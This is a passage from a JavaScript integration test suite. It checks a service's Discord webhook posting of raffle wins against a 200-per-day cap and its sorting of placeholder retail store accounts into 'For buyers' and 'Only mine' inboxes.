    sqlRun(`INSERT INTO raffle_posts (key_hash, mail, acct, posted_at, sent) VALUES ${Array.from({ length: 188 - used }, (_, i) => `('${gHash}', 'fill${i}', 'fill', ${Date.now() - 2 * 3600e3}, 1)`).join(", ")}`);
    try {
      const wins = Array.from({ length: 12 }, (_, i) => rafOwn("Sample Cap Box " + (i + 1))), t0 = buyerHookPosts.length;
      sqlRun(RAF_LEASE_FAIL);
      try { await rafMine(ginaKey, { wins }); } finally { await dropTriggerVerified("raf_lease_fail"); }
      assert.deepEqual(rafPosted(t0), [wins.slice(0, 10).map((w) => w.product)], "message 1 went, message 2 never did");
      assert.equal(dbRows(`SELECT COUNT(*) AS n FROM raffle_posts WHERE key_hash = '${gHash}' AND posted_at > ${Date.now() - 86400000}`)[0].n, 200, "the day's 200");
      rafAge(wins);
      const fresh = rafOwn("Sample Cap New");
      const later = await rafMine(ginaKey, { wins: [fresh, ...wins] });
      assert.deepEqual(later.body.res, ["limit", ...wins.map(() => "posted")], "the claims taken over at the cap, the new one first or not");
      mineTally(later.body);
      const got = new Set(rafPosted(t0).flat());
      assert.deepEqual(wins.filter((w) => !got.has(w.product)), [], "each of the 12 reached Discord");
      assert.ok(!got.has("Sample Cap New"), "not past 200");
      assert.deepEqual(rafClaims(wins), { n: 12, sent: 12 });
      assert.deepEqual((await rafMine(ginaKey, { wins: [wins[11], fresh] })).body.res, ["already", "limit"]);
    } finally { sqlRun("DELETE FROM raffle_posts WHERE acct = 'fill'"); }
  });
  // Two calls at once, both reading before either claims (the seller's posts to a buyer and the buyer's own FAFO, or two of its
  // computers): requests to the local runtime don't interleave there, so rafflePostWins runs here in Node, on one SQLite
  // database made from schema.sql whose calls yield as a remote D1's do. Each claim checks the day's 200 in the claim batch's
  // own transaction, so together they never pass them (the third review of 1.9.167: they posted 210 in a day).
  await test("two calls at once near 200 a day: together they never pass the day's 200", async () => {
    const { DatabaseSync } = await import("node:sqlite");
    const src = readFileSync(join(root, "src", "index.js"), "utf8");
    const cut = (head) => { const s = src.indexOf(head); assert.ok(s >= 0, head); let i = src.indexOf("{", s), d = 0; do { d += src[i] === "{" ? 1 : src[i] === "}" ? -1 : 0; i++; } while (d); return src.slice(s, i); };
    const line = (re) => { const m = src.match(re); assert.ok(m, String(re)); return m[0]; };
    const code = [line(/^const RAFFLE_POST_ROWS = .*$/m), line(/^const rafflePostPairs = .*$/m), cut("async function rafflePostWins(")].join("\n");
    const tick = () => new Promise((r) => setImmediate(r)), posted = [];
    const postWins = new Function("RAFFLE_POSTS_PER_DAY", "RAFFLE_CLAIM_STALE_MS", "raffleEmbeds", "raffleChunks", "raffleHookSend", code + "\nreturn rafflePostWins;")(
      200, 15 * 60000, (wins) => ({ embeds: wins.map((w) => ({ title: w.product })) }),
      (embeds) => { const out = []; for (let i = 0; i < embeds.length; i += 10) out.push(embeds.slice(i, i + 10).map((_, j) => i + j)); return out; },
      async (url, payload) => { await tick(); posted.push(...payload.embeds.map((e) => e.title)); return { ok: true }; });
    const db = new DatabaseSync(":memory:");
    db.exec(readFileSync(join(root, "schema.sql"), "utf8"));
    // D1's shape: prepare().bind() then first, all or run, and batch() in one transaction; each call yields first.
    const stmt = (sql, args = []) => ({ sql, args, bind: (...a) => stmt(sql, a),
      all: async () => { await tick(); return { results: db.prepare(sql).all(...args) }; },
      first: async () => { await tick(); return db.prepare(sql).get(...args) ?? null; },
      run: async () => { await tick(); return { meta: db.prepare(sql).run(...args) }; } });
    const env = { DB: { prepare: (sql) => stmt(sql), batch: async (list) => {
      await tick(); db.exec("BEGIN");
      try { const out = list.map((x) => ({ results: db.prepare(x.sql).all(...x.args) })); db.exec("COMMIT"); return out; } catch (e) { db.exec("ROLLBACK"); throw e; } } } };
    const K = "k".repeat(64), now = Date.now(), hook = { url: "https://discord.com/api/webhooks/1/sample" };
    db.prepare("INSERT INTO raffle_webhooks (key_hash, url, set_at, last_ok, last_error, posted) VALUES (?, ?, ?, ?, NULL, 0)").run(K, hook.url, now, now);
    const fill = db.prepare("INSERT INTO raffle_posts (key_hash, mail, acct, posted_at, sent) VALUES (?, ?, ?, ?, 1)");
    for (let i = 0; i < 195; i++) fill.run(K, "fill" + i, "fill", now - 3600e3);
    const win = (p) => ({ mail: "m-" + p, acct: "a-" + p, product: p, cut: 0, due: now + 86400e3, tz: "CT", account: null });
    const [ra, rb] = await Promise.all([postWins(env, K, ["A1", "A2", "A3", "A4", "A5"].map(win), now, hook),
      postWins(env, K, ["B1", "B2", "B3", "B4", "B5"].map(win), now + 1, hook)]);
    const res = [...ra, ...rb], day = db.prepare("SELECT count(*) AS n FROM raffle_posts WHERE key_hash = ? AND posted_at > ?").get(K, Date.now() - 86400e3).n;
    assert.equal(day, 200, "the day's 200: " + res.join(","));
    assert.equal(posted.length, 5, posted.join(","));
    assert.deepEqual(res.filter((r) => r !== "posted" && r !== "limit"), [], res.join(","));
  });
  await test("admin shows the webhooks for wins (none are kept for buyers), never a link, a product or an account", async () => {
    const r = await fetchOnce(BASE + "/admin/raffles", { headers: { authorization: "Bearer test-admin-token" } });
    const text = await r.text(), d = JSON.parse(text);
    const hooks = dbRows("SELECT COUNT(*) AS n, SUM(posted) AS posted, SUM(CASE WHEN last_error IS NOT NULL THEN 1 ELSE 0 END) AS failing FROM raffle_webhooks")[0];
    assert.deepEqual(d, { hooks: { set: hooks.n, posted: hooks.posted, failing: hooks.failing } });
    assert.deepEqual([hooks.n, hooks.failing], [2, 1], "Gina's, and Frank's with the error Send test left");
    assert.ok(!/@|Sample|Night|Bundle|buyerhook|tok_/.test(text), "no product, account or link");
    assert.equal((await fetchOnce(BASE + "/admin/raffles")).status, 401);
    // Nothing about a win, nor a webhook's link, is logged.
    const log = workerLog();
    assert.ok(log.includes("/raffles"), "the log is this worker's");
    for (const x of ["Sample Collection", "Sample Old Night", "Sample Own", "Sample Box", "Sample Lease", "Sample Cap", "pat.sample", "tok_gina_raffle", "tok_frank_raffle"]) assert.ok(!log.includes(x), "not logged: " + x);
  });

  console.log("\nInboxes on the one list (2026-10-23)");
  // Bob's FAFO sends order alerts (above), so it's the owner's here; Owen is a buyer. Every account these tests add is
  // ibx.…@example.com, and the free ones already on the list are held while they run, so the tests know which are free.
  let ibLink, owenKey, ibIds = {}, ibN = 0, ibStock0 = [], ibLimit0 = [];
  const bobHash = await keyHash(bobKey);
  const ibPage = async (q = {}) => { const r = await view(ibLink, q); return unescape(await r.text()); };
  const ibAfter = async (location) => { const r = await fetchOnce(new URL(location, ibLink)); return unescape(await r.text()); };
  const ibPost = async (body) => { const r = await sendRaw(ibLink, body); assert.equal(r.status, 303, "back to the list: " + JSON.stringify(body)); return r; };
  // Requests go through fetchOnce: the database reads between them leave wrangler's idle connections closed.
  const ibAdmin = async () => (await fetchOnce(BASE + "/admin/accounts", { headers: { authorization: "Bearer test-admin-token" } })).json();
  const ibDone = (location) => new URLSearchParams(location.split("?")[1]).get("done");
  const ibErr = (location) => new URLSearchParams(location.split("?")[1]).get("err");
  const inboxNameOf = (e) => (dbRows(`SELECT b.name FROM account_inbox_of i JOIN account_inboxes b ON b.id = i.inbox_id WHERE i.email_norm = '${e}'`)[0] || {}).name || null;
  const ibAdd = async (inbox, lines) => ibPost({ action: "add", inbox: inbox || "", accounts: lines.join("\n") });
  const ibBatch = async (key, who, names) => {
    const before = webhookPosts.length;
    const r = await fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + key, "content-type": "application/json" },
      body: JSON.stringify({ files: [tgFile(names)], name: who, slots: names.length, batch: "ib" + rid(), stores: [{ name: "Target", n: names.length, seller: names.length }] }) });
    assert.equal(r.status, 200, await r.clone().text());
    const d = await r.json(), m = batchPost(before);
    assert.ok(m, "posted");
    return { d, m, emails: emailsOf(aycdOf(m)[0]), posts: webhookPosts.slice(before) };
  };
  await test("setup: the owner's list link, Owen (a buyer), and the free accounts on the list held", async () => {
    sqlRun(`UPDATE requests SET created_at = created_at - 3600000 WHERE created_at > ${Date.now() - 3600000}`);
    const r = await askList(bobKey);
    assert.equal(r.status, 200); ibLink = listLink(r.m.content); assert.ok(ibLink);
    owenKey = await newKey("owen");
    ibStock0 = dbRows("SELECT store, low_at, empty_at FROM account_stock WHERE store = '*'");
    ibLimit0 = dbRows(`SELECT key_hash, slot_limit, updated_at FROM slot_limits WHERE key_hash = '${bobHash}'`);
    // The '*' stock flags start clear (the alert test below counts on it), Bob can be given as many as these tests need, and
    // the free accounts already on the list are held.
    sqlRun("DELETE FROM account_stock WHERE store = '*'");
    sqlRun(`INSERT OR REPLACE INTO slot_limits (key_hash, slot_limit, updated_at) VALUES ('${bobHash}', 200, ${Date.now()})`);
    sqlRun("UPDATE accounts SET key_hash = 'held-for-inbox-test' WHERE store = '*' AND key_hash IS NULL");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM account_inboxes")[0].n, 0, "no inboxes yet");
  });
  await test("with no inboxes the list is as before, with an Inboxes panel to make the first one", async () => {
    const add = await ibAdd("", ["ibx.a1@example.com:Pw-a1", "ibx.a2@example.com:Pw-a2", "ibx.a3@example.com:Pw-a3"]);
    assert.equal(ibDone(add.location), "Added 3 to your list.", "no inbox to pick: added as before");
    ibN = dbRows("SELECT COUNT(*) AS n FROM accounts WHERE store = '*'")[0].n;
    const p = await ibPage();
    assert.ok(p.includes("<h3>Inboxes</h3>") && p.includes("Until you make one, every account is for buyers.") && p.includes("<details open><summary>New inbox</summary>"), p.slice(0, 3000));
    assert.ok(p.includes(`<input type="checkbox" checked name="adopt" value="1"><span>Put the ${ibN} accounts that have no inbox in it</span>`), "the first inbox takes them, to start");
    assert.ok(p.includes(`aria-label="Tick every Target and Pokémon Center account"> Target and Pokémon Center <span class="count">3 free of ${ibN}</span></h3>`), "one section, as before");
    assert.ok(!p.includes('name="to_inbox"') && !p.includes('<select name="inbox"') && !p.includes('class="tag'), "no inbox to pick or move to");
    assert.equal((p.match(/ checked>/g) || []).length, 0, "nothing ticked");
    assert.deepEqual((await ibAdmin()).inboxes, []);
  });
  await test("making inboxes: the first, For buyers, takes the accounts with no inbox; two Only mine ones", async () => {
    const a = await ibPost({ action: "inbox-new", name: "  buyers-inbox@example.com ", kind: "buyers", adopt: "1" });
    assert.equal(ibDone(a.location), `Made buyers-inbox@example.com, an inbox For buyers. Put the ${ibN} accounts that had no inbox in it.`);
    assert.equal(ibErr((await ibPost({ action: "inbox-new", name: "BUYERS-INBOX@example.com", kind: "mine" })).location), "You have an inbox named BUYERS-INBOX@example.com already.");
    assert.equal(ibErr((await ibPost({ action: "inbox-new", name: "   ", kind: "mine" })).location), "Name the inbox: the email address its accounts' mail goes to, say.");
    assert.equal(ibErr((await ibPost({ action: "inbox-new", name: "x".repeat(121), kind: "mine" })).location), "That name is too long: 120 characters at most.");
    await view(ibLink, { action: "inbox-new", name: "by-get@example.com", kind: "buyers" });
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM account_inboxes WHERE name_norm = 'by-get@example.com'")[0].n, 0, "a link (GET) makes nothing");
    const b = await ibPost({ action: "inbox-new", name: "mine-a@example.com", kind: "mine" });
    assert.equal(ibDone(b.location), "Made mine-a@example.com, an Only mine inbox: only your own FAFO's slots get its accounts.");
    const c = await ibPost({ action: "inbox-new", name: "mine-b@example.com", kind: "mine", adopt: "1" });
    assert.equal(ibDone(c.location), "Made mine-b@example.com, an Only mine inbox: only your own FAFO's slots get its accounts.", "none left without an inbox");
    assert.deepEqual(dbRows("SELECT name, name_norm, mine FROM account_inboxes ORDER BY created_at"), [
      { name: "buyers-inbox@example.com", name_norm: "buyers-inbox@example.com", mine: 0 }, { name: "mine-a@example.com", name_norm: "mine-a@example.com", mine: 1 },
      { name: "mine-b@example.com", name_norm: "mine-b@example.com", mine: 1 }]);
    ibIds = Object.fromEntries(dbRows("SELECT id, name FROM account_inboxes").map((x) => [x.name, x.id]));
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM account_inbox_of WHERE inbox_id = '${ibIds["buyers-inbox@example.com"]}'`)[0].n, ibN, "every account of the list");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM account_inbox_of")[0].n, ibN);
  });
  await test("the page shows the inboxes and a section for each with its counts; search looks in the inbox's name", async () => {
    const [A, B] = [ibIds["buyers-inbox@example.com"], ibIds["mine-a@example.com"]];
    const p = await ibPage();
    assert.ok(p.includes(`<strong>buyers-inbox@example.com</strong> <span class="tag">For buyers</span><br><span class="count">${ibN} accounts, 3 free</span>`), p.slice(0, 4000));
    assert.ok(p.includes('<strong>mine-a@example.com</strong> <span class="tag mine">Only mine</span><br><span class="count">0 accounts, 0 free</span>'));
    assert.ok(p.includes("For buyers: buyers' slots get these. Only mine: only slots sent from your own FAFO, the one that sends order alerts, get these; they're used before the For buyers ones."), "what each is for");
    assert.ok(!p.includes("Until you make one") && p.includes("<details><summary>New inbox</summary>") && !p.includes('name="adopt"'), "New inbox, folded, with no accounts to take");
    for (const [id, name] of [[A, "buyers-inbox@example.com"], [B, "mine-a@example.com"]])
      assert.ok(p.includes(`<input type="hidden" name="inbox" value="${id}"><button class="ed" type="submit" name="action" value="inbox" aria-label="Edit ${name}: rename it, change who gets its accounts, or delete it">Edit…</button>`), "each inbox's Edit…, to its page");
    assert.ok(!p.includes('value="inbox-mine"') && !p.includes('value="inbox-delete"'), "who gets its accounts changes on its page, which says what that does first, never in one click here");
    assert.ok(p.includes(`<section class="store" data-store="*" data-inbox="${A}"><h3><input type="checkbox" class="all js" hidden data-store="*" aria-label="Tick every account in buyers-inbox@example.com"> buyers-inbox@example.com <span class="tag">For buyers</span> <span class="count">3 free of ${ibN}</span></h3>`), "its section");
    assert.ok(!p.includes(`data-inbox="${B}"`) && !p.includes('data-inbox="none"'), "no section for an empty inbox, nor No inbox");
    assert.ok(p.includes('data-q="ibx.a1@example.com target and pokemon center buyers-inbox@example.com for buyers free"'), "the search looks in its inbox");
    assert.ok(p.includes('<select name="to_inbox" aria-label="The inbox to move the ticked accounts to"><option value="" selected disabled>Move to inbox…</option>') && p.includes('value="move-inbox">Move</button>'), "the bar moves ticked ones");
    assert.ok(p.includes(`<option value="${B}">Only mine · mine-a@example.com</option>`) && p.includes(`<option value="none">For buyers · No inbox</option></select>`), "what each is for first, so a narrow select never cuts it off");
    assert.ok(p.includes('<label>Inbox<select name="inbox"') && p.includes('<option value="" selected disabled>Choose an inbox…</option>'), "Add asks for the inbox");
    assert.deepEqual((await ibAdmin()).inboxes, [{ name: "buyers-inbox@example.com", mine: false, total: ibN, free: 3 }, { name: "mine-a@example.com", mine: true, total: 0, free: 0 },
      { name: "mine-b@example.com", mine: true, total: 0, free: 0 }]);
  });
  await test("Add needs an inbox once there are some, and puts the accounts in it; one already on the list stays in its own", async () => {
    const B = ibIds["mine-a@example.com"], lines = ["ibx.m1@example.com:Pw-m1", "ibx.m2@example.com:Pw-m2", "ibx.a1@example.com:Other-pw"];
    const none = await send(ibLink, { action: "add", accounts: lines.join("\n"), password: "" });
    const t = unescape(await none.text());
    assert.equal(none.status, 200);
    assert.ok(t.includes('<p class="err">Choose the inbox they go in.</p>') && t.includes(lines.join("\n") + "</textarea>"), "asked again, with what was typed");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm LIKE 'ibx.m%'")[0].n, 0, "nothing added");
    const forged = unescape(await (await send(ibLink, { action: "add", inbox: "nope", accounts: lines.join("\n") })).text());
    assert.ok(forged.includes(`<p class="err">That inbox isn't there any more: choose another.</p>`), "an inbox that isn't there");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm LIKE 'ibx.m%'")[0].n, 0, "still nothing added");
  });
  await test("Add with an inbox puts the new ones in it", async () => {
    const B = ibIds["mine-a@example.com"];
    const r = await ibAdd(B, ["ibx.m1@example.com:Pw-m1", "ibx.m2@example.com:Pw-m2", "ibx.a1@example.com:Other-pw"]);
    assert.equal(ibDone(r.location), "Added 2 to your list, in mine-a@example.com. 1 was already on it, and kept its password (Edit changes one). 1 already in another inbox stayed there (Move to inbox moves it).");
    assert.deepEqual(["ibx.m1@example.com", "ibx.m2@example.com", "ibx.a1@example.com"].map(inboxNameOf), ["mine-a@example.com", "mine-a@example.com", "buyers-inbox@example.com"]);
    assert.equal(dbRows("SELECT password FROM accounts WHERE email_norm = 'ibx.a1@example.com'")[0].password, "Pw-a1");
  });
  await test("an offer's review link asks which inbox the accounts go in, and adds them to it", async () => {
    const C = ibIds["mine-b@example.com"];
    // Through fetchOnce: the database reads above can leave wrangler's idle connection closed.
    const offer = await fetchOnce(BASE + "/accounts/offer", { method: "POST", headers: { authorization: "Bearer " + owenKey, "content-type": "application/json" },
      body: JSON.stringify({ store: "pokemoncenter", storeName: "Pokémon Center", name: "Owner", accounts: [{ email: "ibx.c1@example.com", password: "Pw-c1" }, { email: "ibx.c2@example.com", password: "Pw-c2" }] }) });
    assert.deepEqual(await offer.json(), { status: "pending", count: 2 });
    await new Promise((ok) => setTimeout(ok, 400));
    const link = offerLink(webhookPosts.at(-1).content); assert.ok(link);
    const html = unescape(await (await fetchOnce(link)).text());
    assert.ok(html.includes('<label>Inbox<select name="inbox" required><option value="" selected disabled>Choose an inbox…</option>') && html.includes(`<option value="${C}">Only mine · mine-b@example.com</option>`), html.slice(0, 3000));
    assert.ok(html.includes('<button class="ok" style="flex:1" type="submit" form="offer-add" name="action" value="add">Add to my list</button>'));
    assert.match(html, /Your list: \d+ accounts, 5 free \(3 for buyers\)\./, "free: ibx.a1-a3 (For buyers) and ibx.m1-m2 (Only mine)");
    const post = (body) => fetchOnce(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), ...body }) }).then(async (r) => unescape(await r.text()));
    assert.ok((await post({ action: "add" })).includes('<p class="err">Choose the inbox they go in.</p>'), "an inbox has to be picked");
    assert.ok((await post({ action: "add", inbox: "gone-id" })).includes(`<p class="err">That inbox isn't there any more: choose another.</p>`));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm LIKE 'ibx.c%'")[0].n, 0, "nothing added yet");
    assert.ok((await post({ action: "add", inbox: C })).includes("<p>Added 2 to your list, in mine-b@example.com.</p>"));
    assert.deepEqual(["ibx.c1@example.com", "ibx.c2@example.com"].map(inboxNameOf), ["mine-b@example.com", "mine-b@example.com"]);
  });
  await test("Move to inbox moves the ticked accounts, given ones too, and says what that means; an account's Edit page moves it too", async () => {
    const [A, C] = [ibIds["buyers-inbox@example.com"], ibIds["mine-b@example.com"]];
    const held = dbRows("SELECT email, email_norm FROM accounts WHERE store = '*' AND key_hash = 'held-for-inbox-test' ORDER BY email_norm LIMIT 1")[0];
    await view(ibLink, { action: "move-inbox", to_inbox: C, email: "ibx.a2@example.com" });
    assert.equal(inboxNameOf("ibx.a2@example.com"), "buyers-inbox@example.com", "a link (GET) moves nothing");
    const r = await postPairs(ibLink, [["action", "move-inbox"], ["to_inbox", C], ["pick", "* ibx.a2@example.com"], ["pick", `* ${held.email_norm}`], ["pick", "walmart nobody@example.com"],
      ["pick", "* ibx.c1@example.com"]], "manual");
    assert.equal(r.status, 303); const loc = r.headers.get("location"); await r.text();
    assert.equal(ibDone(loc), "Moved 2 accounts to mine-b@example.com (Only mine). 1 was in it already. "
      + "One is with a buyer, who keeps it until it's given back; after that only your own FAFO's slots get it.", "the given one said once");
    assert.equal(ibErr(loc), "1 on a store's own list stayed as it was: inboxes are for your list.");
    assert.deepEqual([inboxNameOf("ibx.a2@example.com"), inboxNameOf(held.email_norm)], ["mine-b@example.com", "mine-b@example.com"]);
    // One account, from its Edit page: its inbox, and a select to move it.
    const ed = await ibPage({ action: "edit", store: "*", email: "ibx.a2@example.com" });
    assert.ok(ed.includes('<p class="small">Inbox: mine-b@example.com · Only mine</p>') && ed.includes(`<option value="${C}" selected>Only mine · mine-b@example.com</option>`) && ed.includes('value="move-inbox">Move it</button>'), ed.slice(0, 3000));
    const back = await ibPost({ action: "move-inbox", email: "ibx.a2@example.com", to_inbox: A });
    assert.equal(ibDone(back.location), "Moved ibx.a2@example.com to buyers-inbox@example.com (For buyers).");
    const out = await ibPost({ action: "move-inbox", email: "ibx.a3@example.com", to_inbox: "none" });
    assert.equal(ibDone(out.location), "Moved ibx.a3@example.com to No inbox (For buyers).");
    const p = await ibAfter(out.location);
    assert.ok(p.includes('<section class="store" data-store="*" data-inbox="none"><h3><input type="checkbox" class="all js" hidden data-store="*" aria-label="Tick every account in No inbox"> No inbox <span class="tag">For buyers</span> <span class="count">1 free of 1</span></h3>'), "a No inbox section");
    assert.ok(p.includes('<strong>No inbox</strong> <span class="tag">For buyers</span><br><span class="count">1 account, 1 free</span>'), "and its line in the panel");
    assert.ok(p.includes('<input type="checkbox" name="adopt" value="1"><span>Put the 1 account that has no inbox in it</span>'), "a new inbox can take it, unticked to start");
    assert.ok(p.includes('data-q="ibx.a2@example.com target and pokemon center buyers-inbox@example.com for buyers free"') && p.includes('data-q="ibx.c1@example.com target and pokemon center mine-b@example.com only mine free"'));
    assert.equal(ibDone((await ibPost({ action: "move-inbox", email: "ibx.a3@example.com", to_inbox: A })).location), "Moved ibx.a3@example.com to buyers-inbox@example.com (For buyers).");
    assert.equal(ibDone((await ibPost({ action: "move-inbox", email: "ibx.a3@example.com", to_inbox: A })).location), "ibx.a3@example.com is in buyers-inbox@example.com already.");
    assert.equal(ibErr((await ibPost({ action: "move-inbox", email: "ibx.a3@example.com", to_inbox: "" })).location), "Pick the inbox to move them to.");
    assert.equal(ibErr((await ibPost({ action: "move-inbox", to_inbox: A })).location), "Tick the accounts to move first.");
  });
  await test("a buyer's slots get only For buyers accounts, never one in an Only mine inbox, and the stock alert counts only those", async () => {
    // Free now: ibx.a1-a3 (For buyers), ibx.m1-m2 and ibx.c1-c2 (Only mine).
    const one = await ibBatch(owenKey, "Owen", ["Owen A", "Owen B"]);
    assert.deepEqual(one.d.accounts, { Target: { asked: 2, got: 2 } });
    assert.ok(one.emails.every((e) => /^ibx\.a[123]@example\.com$/.test(e)), "For buyers ones: " + one.emails);
    assert.ok(one.posts.some((x) => x.content.startsWith("⚠️ **Only 1 account left** on your list for Use Assigned Account.")), "1 left for buyers, though 4 Only mine ones are free: " + JSON.stringify(one.posts.map((x) => x.content.slice(0, 60))));
    const two = await ibBatch(owenKey, "Owen", ["Owen C", "Owen D"]);
    assert.deepEqual(two.d.accounts, { Target: { asked: 2, got: 1 } });
    assert.match(two.emails[0], /^ibx\.a[123]@example\.com$/); assert.equal(two.emails[1], "", "the other waits");
    assert.ok(two.m.content.includes("\nTarget 2 (1 assigned account, 1 needs an account: your list has none for buyers, only in your Only mine inboxes)\n"), two.m.content);
    assert.ok(two.posts.some((x) => x.content.startsWith("🚫 **No accounts left** on your list for Use Assigned Account.")), "none left for buyers");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE store = '*' AND key_hash IS NULL AND email_norm LIKE 'ibx.%'")[0].n, 4, "the Only mine ones are still free");
    const three = await ibBatch(owenKey, "Owen", ["Owen E"]);
    assert.deepEqual(three.d.accounts, { Target: { asked: 1, got: 0 } }, "none while only Only mine ones are free");
  });
  await test("the owner's slots get Only mine accounts first, then For buyers ones once those run out", async () => {
    const A = ibIds["buyers-inbox@example.com"];
    assert.equal(ibDone((await ibAdd(A, ["ibx.a4@example.com:Pw-a4", "ibx.a5@example.com:Pw-a5"])).location), "Added 2 to your list, in buyers-inbox@example.com.");
    const names = ["Mo One", "Mo Two", "Mo Three", "Mo Four", "Mo Five", "Mo Six"];
    const b = await ibBatch(bobKey, "Owner", names);
    assert.deepEqual(b.d.accounts, { Target: { asked: 6, got: 6 } });
    assert.deepEqual(b.emails.slice(0, 4).sort(), ["ibx.c1@example.com", "ibx.c2@example.com", "ibx.m1@example.com", "ibx.m2@example.com"], "Only mine ones first: " + b.emails);
    assert.deepEqual(b.emails.slice(4).sort(), ["ibx.a4@example.com", "ibx.a5@example.com"], "then For buyers ones");
    for (const [i, n] of names.entries()) assert.equal(masterFor(n)[0].email, b.emails[i]);
  });
  await test("Reassign follows the inboxes: a buyer's never gets an Only mine account, typed or picked; the owner's gets one first", async () => {
    const [A, B] = [ibIds["buyers-inbox@example.com"], ibIds["mine-a@example.com"]];
    await ibAdd(B, ["ibx.m3@example.com:Pw-m3"]);
    const oa = masterFor("Owen A")[0], ob = masterFor("Owen B")[0], who = `license …${oa.key_last4}`;
    const ask = await ibPage({ action: "reassign", email: oa.email_norm });
    assert.ok(ask.includes('<input type="radio" name="how" value="list" disabled><span>A free account from my list, picked at random <span class="hint">(none free)</span>'), "none a buyer can get: " + ask.slice(0, 3000));
    assert.ok(ask.includes("A buyer's slots never get one from an Only mine inbox. A new one you type goes in the inbox of the one it replaces."));
    const r1 = await ibPost({ action: "do-reassign", email: oa.email_norm, how: "list", old: "remove" });
    assert.equal(ibErr(r1.location), `${oa.email} got no new account: the only free ones left are in your Only mine inboxes, which buyers never get.`);
    assert.equal(masterFor("Owen A")[0].email, oa.email, "unchanged");
    const typed = await send(ibLink, { action: "do-reassign", email: oa.email_norm, how: "these", old: "remove", accounts: "ibx.m3@example.com" });
    assert.ok(unescape(await typed.text()).includes(`<p class="err">ibx.m3@example.com is in mine-a@example.com, an Only mine inbox: only your own FAFO's slots get those, and ${who}, Owen A is a buyer's. Type another, or move it to a For buyers inbox first.</p>`));
    assert.equal(masterFor("Owen A")[0].email, oa.email, "unchanged");
    // A new one, typed: it goes in the inbox of the one it replaces.
    const r2 = await ibPost({ action: "do-reassign", email: oa.email_norm, how: "these", old: "remove", accounts: "ibx.new1@example.com:Pw-n1" });
    assert.ok(ibErr(r2.location).includes("ibx.new1@example.com went in buyers-inbox@example.com, the inbox of the one it replaces."), ibErr(r2.location));
    assert.equal(masterFor("Owen A")[0].email, "ibx.new1@example.com"); assert.equal(inboxNameOf("ibx.new1@example.com"), "buyers-inbox@example.com");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM account_inbox_of WHERE email_norm = '${oa.email_norm}'`)[0].n, 0, "the old one left the list, and its inbox");
    // Picked: a For buyers one, never the free Only mine one.
    await ibAdd(A, ["ibx.a6@example.com:Pw-a6"]);
    await ibPost({ action: "do-reassign", email: ob.email_norm, how: "list", old: "free" });
    assert.equal(masterFor("Owen B")[0].email, "ibx.a6@example.com");
    assert.equal(inboxNameOf(ob.email_norm), "buyers-inbox@example.com", "the old one, back free, stays in its inbox");
    // The owner's: the Only mine one first, though a For buyers one is free too.
    await ibAdd(A, ["ibx.a7@example.com:Pw-a7"]);
    const mo = masterFor("Mo Six")[0];
    const oask = await ibPage({ action: "reassign", email: mo.email_norm });
    assert.ok(oask.includes('<span class="hint">(') && oask.includes("Your own FAFO's slots get one from an Only mine inbox first."), oask.slice(0, 3000));
    await ibPost({ action: "do-reassign", email: mo.email_norm, how: "list", old: "free" });
    assert.equal(masterFor("Mo Six")[0].email, "ibx.m3@example.com");
    assert.equal(dbRows("SELECT key_hash FROM accounts WHERE store = '*' AND email_norm = 'ibx.a7@example.com'")[0].key_hash, null, "the For buyers one stays free");
  });
  await test("an inbox with accounts can't be deleted, an empty one can; renaming and switching what it's for", async () => {
    const [B, C] = [ibIds["mine-a@example.com"], ibIds["mine-b@example.com"]];
    const nB = dbRows(`SELECT COUNT(*) AS n FROM account_inbox_of WHERE inbox_id = '${B}'`)[0].n;
    assert.equal(ibErr((await ibPost({ action: "inbox-delete", inbox: B })).location), `mine-a@example.com has ${nB} accounts: move them to another inbox first (tick them, then Move to inbox).`);
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM account_inboxes WHERE id = '${B}'`)[0].n, 1, "still there");
    await ibPost({ action: "inbox-new", name: "spare@example.com", kind: "buyers" });
    const S = dbRows("SELECT id FROM account_inboxes WHERE name = 'spare@example.com'")[0].id;
    const sp = await ibPage({ action: "inbox", inbox: S });
    assert.ok(sp.includes("<h2>An inbox</h2>") && sp.includes(`value="inbox-delete">Delete spare@example.com</button>`), sp.slice(0, 2500));
    assert.ok(sp.includes("It has no free accounts now: making it Only mine keeps the ones that come free later for your own FAFO's slots."), "what Only mine does, before it's done");
    const ap = await ibPage({ action: "inbox", inbox: ibIds["buyers-inbox@example.com"] });
    const elseFree = dbRows(`SELECT COUNT(*) AS n FROM accounts m WHERE store = '*' AND key_hash IS NULL AND COALESCE(offer_id, '') NOT LIKE 'reuse:%' AND NOT EXISTS
      (SELECT 1 FROM account_inbox_of i JOIN account_inboxes b ON b.id = i.inbox_id WHERE i.email_norm = m.email_norm AND (b.mine = 1 OR b.name = 'buyers-inbox@example.com'))`)[0].n;
    assert.match(ap, new RegExp(`Making it Only mine stops buyers' slots getting its \\d+ free accounts?, starting with the next batch: they'd have ${elseFree} free accounts? left on your list\\.`), ap.slice(0, 2500));
    await view(ibLink, { action: "inbox-delete", inbox: S });
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM account_inboxes WHERE id = '${S}'`)[0].n, 1, "a link (GET) deletes nothing");
    assert.equal(ibDone((await ibPost({ action: "inbox-delete", inbox: S })).location), "Deleted spare@example.com.");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM account_inboxes WHERE id = '${S}'`)[0].n, 0);
    // Its page: rename, switch, and how to delete one with accounts.
    const cp = await ibPage({ action: "inbox", inbox: C });
    assert.ok(cp.includes('<input type="hidden" name="mine" value="0"><div class="row"><button class="no" type="submit" name="action" value="inbox-mine">Make it For buyers</button>')
      && cp.includes("Move its") && cp.includes("then Move to inbox.") && !cp.includes('value="inbox-delete"'), cp.slice(0, 2500));
    assert.equal(ibDone((await ibPost({ action: "inbox-rename", inbox: C, name: " mine-c@example.com " })).location), "Renamed mine-b@example.com to mine-c@example.com.");
